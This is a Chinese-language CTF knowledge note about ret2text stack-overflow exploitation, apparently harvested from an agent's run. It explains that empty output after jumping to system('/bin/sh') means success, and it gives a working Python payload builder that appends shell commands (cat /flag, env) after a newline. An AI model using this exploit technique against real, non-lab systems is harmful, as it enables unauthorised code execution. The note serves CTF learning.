---
id: ret2text-shell-no-output-append-commands
name: ret2text 拿到 shell 后无回显：payload 后追加换行+命令，别当成利用失败
description: ret2text 跳到 system("/bin/sh") 后只发 payload 会返回空输出（shell 已起但无命令），必须在 payload 后追加 \n + 命令串才能读到 flag；同时用 env 里的假 FLAG 与 /flag 文件互证。
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-03
---

# ret2text 拿到 shell 后无回显：payload 后追加换行+命令，别当成利用失败

## 触发信号
- 无 PIE / 无 canary 的 ELF，`main` 里 `gets(rbp-0xf)` 之类溢出，二进制里有个函数直接 `system("/bin/sh")`（`.rodata` 里 `ok,bye!!!\x00/bin/sh\x00` 这种紧邻布局是典型特征）。
- 按 `pad + p64(ret) + p64(fun)` 发过去，`send_input` 返回 **`[no output]`**（空），团队开始怀疑「偏移算错了」「对齐 gadget 不对」「远程挂了」，准备改偏移重发。
- 注意：`gets` 读到 `\n` 就停，所以 payload 里的地址字节（含 `\x00`）能完整写入，但**换行之后的字节不会被 gets 消费**——它们留在 socket 缓冲区里，正好成为 shell 的第一条命令。

## 步骤
1. **先确认「空输出」不是失败**：`system("/bin/sh")` 成功时 shell 只是静默等待 stdin，不会打印任何东西。判据是「没有崩溃/没有 EOF/连接没断」，而不是「有输出」。
2. **第二次发送 = payload + `\n` + 命令串**（一次投递，别分两次，避免交互式 shell 的往返超时）：
   ```python
   import struct
   p64 = lambda x: struct.pack('<Q', x)
   OFF, RET, FUN = 23, 0x401200, 0x401186
   payload = b'A'*OFF + p64(RET) + p64(FUN)
   cmd = b'\necho FLAG; cat /flag 2>/dev/null; env\n'
   print((payload + cmd).hex())
   ```
   用 `;` 串命令（某条失败不中断），末尾 `env` 顺带把环境变量全打出来。
3. **读回显时注意第一行是 shell 的报错**：`/bin/sh: 1: AAAAAAAAAAAAAAAAAAAAAAA@\x??@: not found` —— 这是 shell 把 payload 尾部（gets 没吃掉的残留字节）当成命令名执行了，**属正常现象，不是利用失败**。真正的输出在它后面。
4. **flag 双源互证**：`env` 里出现 `FLAG=not_flag` 这类无花括号的假值，而 `cat /flag` 输出 `PREFIX{...}` 形态的真值 → 以文件为准，环境变量是诱饵。两者同时出现恰好证明 shell 真实且命令确实执行了。
5. **提交前用正则从原始输出里提取并做 hex 校验**，别手抄：
   ```python
   import re
   m = re.search(r'[A-Za-z0-9_]*\{[^}]*\}', raw)
   print(len(m.group(0)), m.group(0).encode().hex())
   ```

## 证据
- 本次实测：第一次 `send_input(hex=payload)` → `[no output]`；第二次 `payload + b'\necho FLAG; cat /flag 2>/dev/null; env\n'` → 返回 `/bin/sh: 1: AAAA...@: not found` + `FLAG` + 真 flag + 完整 env（含 `FLAG=not_flag`）。
- 静态侧核对：`fun@0x401186` = `push rbp; mov rbp,rsp; lea rdi,[rip+0xe8a]`（目标 `0x40201b` = `/bin/sh`）`; call system@plt; nop; pop rbp; ret`；`main` 里 `lea rax,[rbp-0xf]` + `call gets` → 偏移 15+8=23；`0x401200` 处字节 `c3` 为干净 `ret`。
- 反证：若偏移错，第二次发送会得到 SIGSEGV/连接断开而不是 shell 报错行；出现 `/bin/sh: 1: ... not found` 说明 shell 确实起来了。

## 坑
- **别把 `[no output]` 当失败去改偏移**：这是 ret2text 到 shell 的**预期**结果。改偏移只会把已经成功的利用改坏。
- **别分两次发送**：先发 payload 再单独发命令，中间的空窗期容易被判超时/连接被回收；一次投递 `payload + \n + cmd` 最稳。
- **`\n` 的位置很关键**：`gets` 在 `\n` 处终止，所以 `\n` 必须紧跟在最后一个地址字节之后；若把命令写在 `\n` 之前，命令字节会被 gets 写进栈（覆盖返回地址之后的内存，无害但命令不会被执行）。
- **别用 `&&`**：`cat /flag && echo ok` 在文件不存在时整链断掉，会误判「shell 没响应」。
- **别信 `$FLAG`**：出题人常把环境变量设成 `not_flag` 筛掉只 echo 环境变量的解法；真 flag 在 `/flag` 文件里。
- **对齐 gadget 仍要前置**：`fun` 里 `call system@plt` 走 glibc，入口 `rsp%16` 必须为 8，否则 `movaps` 崩；`pad + p64(ret) + p64(fun)` 是标准形态。
